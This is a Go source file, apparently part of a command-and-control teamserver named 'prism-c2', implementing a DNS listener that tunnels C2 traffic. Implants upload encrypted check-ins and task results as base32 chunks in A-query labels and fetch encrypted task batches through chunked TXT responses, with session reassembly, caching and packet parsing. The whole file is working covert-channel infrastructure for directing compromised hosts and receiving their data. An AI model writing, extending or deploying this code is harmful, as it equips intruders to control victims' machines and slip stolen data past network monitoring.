package listeners

import (
	"context"
	"encoding/base32"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"log"
	"net"
	"strings"
	"sync"
	"time"

	"github.com/prism-c2/teamserver/internal/agents"
	"github.com/prism-c2/teamserver/internal/crypto"
	"github.com/prism-c2/teamserver/internal/tasks"
)

// Minimal DNS server for C2 comms without external dependencies.
// Handles A queries for data upload (base32 in labels) and TXT queries for download.

type DNS struct {
	addr   string
	domain string
	store  *agents.Store
	queue  *tasks.Queue
	crypto *crypto.Context

	inbound map[string]*dnsSession // key: prefix (e.g. "checkin.<id>")
	mu      sync.Mutex

	// Download cache: per-agent encrypted task blob so a multi-chunk TXT fetch
	// doesn't drain the task queue on every chunk request.
	downloads map[string]*downloadCache
	ctx        context.Context
	cancel     context.CancelFunc
}

type dnsSession struct {
	chunks  map[uint32][]byte
	created time.Time
}

type downloadCache struct {
	encrypted []byte
	created   time.Time
}

const (
	dnsSessionTTL   = 2 * time.Minute
	downloadCacheTTL = 30 * time.Second
	chunkSize       = 180 // safe for TXT
)

func NewDNS(addr, domain string, store *agents.Store, queue *tasks.Queue, c *crypto.Context) *DNS {
	ctx, cancel := context.WithCancel(context.Background())
	return &DNS{
		addr:      addr,
		domain:    domain,
		store:     store,
		queue:     queue,
		crypto:    c,
		inbound:   make(map[string]*dnsSession),
		downloads: make(map[string]*downloadCache),
		ctx:       ctx,
		cancel:    cancel,
	}
}

func (d *DNS) Start() error {
	pc, err := net.ListenPacket("udp", d.addr)
	if err != nil {
		return err
	}
	defer pc.Close()

	// Reaper: drop stale inbound sessions and download caches so a spoofed or
	// abandoned sender can't bleed memory forever.
	go d.reaper()

	go func() {
		<-d.ctx.Done()
		pc.Close()
	}()

	buf := make([]byte, 4096)
	for {
		n, addr, err := pc.ReadFrom(buf)
		if err != nil {
			// Socket closed (shutdown) or transient error.
			select {
			case <-d.ctx.Done():
				return nil
			default:
			}
			continue
		}
		// Copy the packet so each goroutine owns its own buffer. Without this
		// every concurrent handlePacket aliases the same backing array and the
		// next ReadFrom scrambles mid-parse.
		pkt := make([]byte, n)
		copy(pkt, buf[:n])
		select {
		case <-d.ctx.Done():
			return nil
		default:
		}
		go d.handlePacket(pc, addr, pkt)
	}
}

// Stop signals the listener and reaper to exit.
func (d *DNS) Stop() {
	if d.cancel != nil {
		d.cancel()
	}
}

func (d *DNS) reaper() {
	t := time.NewTicker(30 * time.Second)
	defer t.Stop()
	for {
		select {
		case <-d.ctx.Done():
			return
		case <-t.C:
			now := time.Now()
			d.mu.Lock()
			for k, s := range d.inbound {
				if now.Sub(s.created) > dnsSessionTTL {
					delete(d.inbound, k)
				}
			}
			for k, c := range d.downloads {
				if now.Sub(c.created) > downloadCacheTTL {
					delete(d.downloads, k)
				}
			}
			d.mu.Unlock()
		}
	}
}

func (d *DNS) handlePacket(pc net.PacketConn, addr net.Addr, pkt []byte) {
	// Minimal DNS parsing: extract the query name from the question section
	if len(pkt) < 12 {
		return
	}

	txnID := pkt[:2]
	qname, qtype, qOff := parseDNSQuestion(pkt[12:])
	if qname == "" {
		return
	}

	// Strip our domain suffix (label-aligned via the leading dot).
	suffix := "." + d.domain + "."
	if !strings.HasSuffix(qname, suffix) && !strings.HasSuffix(qname, "."+d.domain) {
		return
	}
	relative := strings.TrimSuffix(qname, ".")
	relative = strings.TrimSuffix(relative, "."+d.domain)

	parts := strings.SplitN(relative, ".", 3)
	if len(parts) < 2 {
		return
	}

	_ = qOff

	switch {
	case qtype == 1: // A record query - data upload
		d.handleUpload(pc, addr, txnID, pkt, qOff, parts)
	case qtype == 16: // TXT query - data download
		d.handleDownload(pc, addr, txnID, pkt, qOff, parts)
	}
}

func (d *DNS) handleUpload(pc net.PacketConn, addr net.Addr, txnID []byte, pkt []byte, qOff int, parts []string) {
	// Format: <seq>.<encoded_chunk>.<prefix>
	// or:     <seq>.end.<prefix>

	seq := parts[0]

	if len(parts) >= 3 && parts[1] == "end" {
		prefix := strings.Join(parts[2:], ".")
		d.finalizeUpload(prefix, addr.String())
		sendDNSAResponse(pc, addr, txnID, pkt, qOff, net.IPv4(1, 2, 3, 0))
		return
	}

	if len(parts) >= 3 {
		encoded := parts[1]
		prefix := strings.Join(parts[2:], ".")

		decoded, err := base32.StdEncoding.WithPadding(base32.NoPadding).DecodeString(strings.ToUpper(encoded))
		if err != nil {
			return
		}

		d.mu.Lock()
		sess, ok := d.inbound[prefix]
		if !ok {
			sess = &dnsSession{chunks: make(map[uint32][]byte), created: time.Now()}
			d.inbound[prefix] = sess
		}
		// Copy the decoded chunk so it doesn't alias any caller buffer.
		chunkCopy := make([]byte, len(decoded))
		copy(chunkCopy, decoded)
		var seqNum uint32
		if _, err := fmt.Sscanf(seq, "%d", &seqNum); err != nil {
			seqNum = 0
		}
		sess.chunks[seqNum] = chunkCopy
		d.mu.Unlock()

		sendDNSAResponse(pc, addr, txnID, pkt, qOff, net.IPv4(1, 2, 3, byte(seqNum)))
	}
}

func (d *DNS) finalizeUpload(prefix, remoteAddr string) {
	d.mu.Lock()
	sess, ok := d.inbound[prefix]
	if ok {
		delete(d.inbound, prefix)
	}
	d.mu.Unlock()

	if !ok {
		return
	}

	// Reassemble chunks in order
	var assembled []byte
	for i := uint32(0); ; i++ {
		chunk, exists := sess.chunks[i]
		if !exists {
			break
		}
		assembled = append(assembled, chunk...)
	}

	if len(assembled) == 0 {
		return
	}

	plaintext, err := d.crypto.Decrypt(assembled)
	if err != nil {
		log.Printf("[!] DNS decrypt failed for %s: %v", prefix, remoteAddr)
		return
	}

	// Route based on prefix type
	if strings.HasPrefix(prefix, "checkin.") {
		// Guard the slice — a short/corrupt blob must not panic the server.
		if len(plaintext) < 16 {
			return
		}
		d.store.Register(plaintext, remoteAddr)
		agentID := hex.EncodeToString(plaintext[:16])
		log.Printf("[+] DNS checkin from %s", agentID[:8])
	} else if strings.HasPrefix(prefix, "result.") {
		// Parse same as HTTPS result handler
		if len(plaintext) >= 28 {
			agentID := hex.EncodeToString(plaintext[:16])
			taskID := le32(plaintext[16:20])
			status := le32(plaintext[20:24])
			// Overflow-safe length check: 28+dataLen computed in uint64 so a
			// huge dataLen can't wrap past the bounds test and panic the slice.
			dataLen := uint64(le32(plaintext[24:28]))
			var data []byte
			if dataLen > 0 && uint64(len(plaintext)) >= 28+dataLen {
				data = plaintext[28 : 28+dataLen]
			}
			d.queue.StoreResult(&tasks.Result{
				TaskID: taskID, AgentID: agentID, Status: status, Data: data,
			})
		}
	}
}

func (d *DNS) handleDownload(pc net.PacketConn, addr net.Addr, txnID, origPkt []byte, qOff int, parts []string) {
	// Format: <seq>.tasks.<agent_id_hex>
	if len(parts) < 3 {
		return
	}

	seq := parts[0]
	category := parts[1]
	agentHex := parts[2]

	if category != "tasks" {
		return
	}

	agentIDBytes, err := hex.DecodeString(agentHex)
	if err != nil || len(agentIDBytes) < 4 {
		return
	}

	// Find full agent ID from partial hex
	fullID := ""
	for _, a := range d.store.List() {
		if strings.HasPrefix(a.ID, agentHex) {
			fullID = a.ID
			break
		}
	}

	var seqNum int
	if _, err := fmt.Sscanf(seq, "%d", &seqNum); err != nil {
		seqNum = 0
	}

	if fullID == "" {
		sendDNSTXTResponse(pc, addr, txnID, origPkt, qOff, "END")
		return
	}

	// Get-or-build the encrypted blob cache. The task queue is serialized ONCE
	// (on cache miss), then chunks are served from the cache. This fixes the
	// bug where every TXT query drained the entire pending queue and lost all
	// tasks beyond the first 180-byte chunk.
	d.mu.Lock()
	cache, ok := d.downloads[fullID]
	if !ok {
		fullIDBytes, _ := hex.DecodeString(fullID)
		serialized := d.queue.Serialize(fullID, fullIDBytes)
		if serialized == nil {
			d.mu.Unlock()
			sendDNSTXTResponse(pc, addr, txnID, origPkt, qOff, "END")
			return
		}
		encrypted, err := d.crypto.Encrypt(serialized)
		if err != nil {
			d.mu.Unlock()
			sendDNSTXTResponse(pc, addr, txnID, origPkt, qOff, "END")
			return
		}
		cache = &downloadCache{encrypted: encrypted, created: time.Now()}
		d.downloads[fullID] = cache
	}
	encrypted := cache.encrypted
	d.mu.Unlock()

	// Serve the requested chunk.
	start := seqNum * chunkSize
	if start >= len(encrypted) {
		// Implant has read everything — send END and clear the cache so a
		// future task batch regenerates fresh.
		d.mu.Lock()
		delete(d.downloads, fullID)
		d.mu.Unlock()
		sendDNSTXTResponse(pc, addr, txnID, origPkt, qOff, "END")
		return
	}
	end := start + chunkSize
	if end > len(encrypted) {
		end = len(encrypted)
	}

	chunk := base64.StdEncoding.EncodeToString(encrypted[start:end])
	sendDNSTXTResponse(pc, addr, txnID, origPkt, qOff, chunk)
}

// parseDNSQuestion extracts the QNAME and QTYPE from the question section of
// a DNS packet. Supports label compression (RFC 1035 4.1.4): a length byte
// with the top two bits set (0xC0) is a 14-bit pointer to another location
// in the packet. Without decompression the teamserver's string extraction
// is empty for any name that uses pointers (which is the standard case in
// the answer section and increasingly in the question too) — the response
// builder still works because it echoes the raw question bytes verbatim, but
// handleUpload/handleDownload would never see the name. The earlier parser
// silently dropped those packets.
//
// `maxDepth` caps the chase to prevent crafted pointer loops (e.g. 0xC0 0x0C
// -> offset 12 -> 0xC0 0x0C ...) from burning CPU.
func parseDNSQuestion(data []byte) (string, uint16, int) {
	const maxDepth = 16
	return parseDNSQuestionInner(data, 0, maxDepth, 0)
}

func parseDNSQuestionInner(data []byte, startAt, maxDepth, depth int) (string, uint16, int) {
	if depth > maxDepth {
		return "", 0, 0
	}
	var name []string
	offset := startAt
	pktEnd := len(data)
	followedPointer := false
	for {
		if offset >= pktEnd {
			return "", 0, 0
		}
		length := int(data[offset])
		if length == 0 {
			offset++
			break
		}
		// Top two bits set = compression pointer.
		if length&0xC0 == 0xC0 {
			if offset+1 >= pktEnd {
				return "", 0, 0
			}
			ptr := int(data[offset]&0x3F)<<8 | int(data[offset+1])
			if ptr >= pktEnd {
				return "", 0, 0
			}
			// Save the post-pointer offset for the caller (so the response
			// echoes the *original* question bytes, including the pointer).
			tailOffset := offset + 2
			// First visit: if we haven't followed a pointer yet, this is
			// where the type/class field begins in the original packet.
			if !followedPointer {
				tailOffset = offset + 2
			}
			// We also need the QTYPE/QCLASS — they live after the
			// uncompressed portion of the question. parseDNSQuestion
			// returns them from the original packet; if the entire
			// name was a pointer, look 4 bytes after the pointer in the
			// original packet.
			var qtype uint16
			if tailOffset+4 <= pktEnd {
				qtype = uint16(data[tailOffset])<<8 | uint16(data[tailOffset+1])
			}
			sub, _, _ := parseDNSQuestionInner(data, ptr, maxDepth, depth+1)
			if sub != "" {
				name = append(name, sub)
			}
			followedPointer = true
			// We've consumed up to the pointer; qtype is from the original
			// packet at the byte after the pointer.
			offset = pktEnd // break outer loop
			if tailOffset+4 <= pktEnd {
				return strings.Join(name, "."), qtype, tailOffset + 4
			}
			return strings.Join(name, "."), 0, tailOffset
		}
		offset++
		if offset+length > pktEnd {
			return "", 0, 0
		}
		name = append(name, string(data[offset:offset+length]))
		offset += length
	}
	if offset+4 > pktEnd {
		return strings.Join(name, "."), 0, offset
	}
	qtype := uint16(data[offset])<<8 | uint16(data[offset+1])
	return strings.Join(name, "."), qtype, offset + 4
}

// sendDNSAResponse builds a well-formed DNS A response: it echoes the question
// section (so the compression pointer 0xC0 0x0C -> offset 12 resolves to a real
// question name) before the answer. Strict resolvers drop responses that
// advertise a question but don't echo one.
func sendDNSAResponse(pc net.PacketConn, addr net.Addr, txnID []byte, origPkt []byte, qOff int, ip net.IP) {
	question := origPkt[12 : 12+qOff]

	resp := make([]byte, 0, 64+len(question))
	resp = append(resp, txnID...)
	resp = append(resp, 0x81, 0x80) // flags: response, recursion available
	resp = append(resp, 0, 1, 0, 1, 0, 0, 0, 0) // qd=1, an=1
	resp = append(resp, question...)             // echoed question
	resp = append(resp, 0xC0, 0x0C)              // pointer to question name
	resp = append(resp, 0, 1, 0, 1)              // type A, class IN
	resp = append(resp, 0, 0, 0, 30)             // TTL 30s
	resp = append(resp, 0, 4)                    // rdlength
	resp = append(resp, ip.To4()...)
	pc.WriteTo(resp, addr)
}

func sendDNSTXTResponse(pc net.PacketConn, addr net.Addr, txnID, origPkt []byte, qOff int, txt string) {
	question := origPkt[12 : 12+qOff]

	resp := make([]byte, 0, 512+len(question))
	resp = append(resp, txnID...)
	resp = append(resp, 0x81, 0x80)
	resp = append(resp, 0, 1, 0, 1, 0, 0, 0, 0)
	resp = append(resp, question...)
	resp = append(resp, 0xC0, 0x0C)
	resp = append(resp, 0, 16, 0, 1) // type TXT, class IN
	resp = append(resp, 0, 0, 0, 30)
	txtBytes := []byte(txt)
	rdLen := 1 + len(txtBytes)
	resp = append(resp, byte(rdLen>>8), byte(rdLen))
	resp = append(resp, byte(len(txtBytes)))
	resp = append(resp, txtBytes...)
	pc.WriteTo(resp, addr)
}

func le32(b []byte) uint32 {
	return uint32(b[0]) | uint32(b[1])<<8 | uint32(b[2])<<16 | uint32(b[3])<<24
}
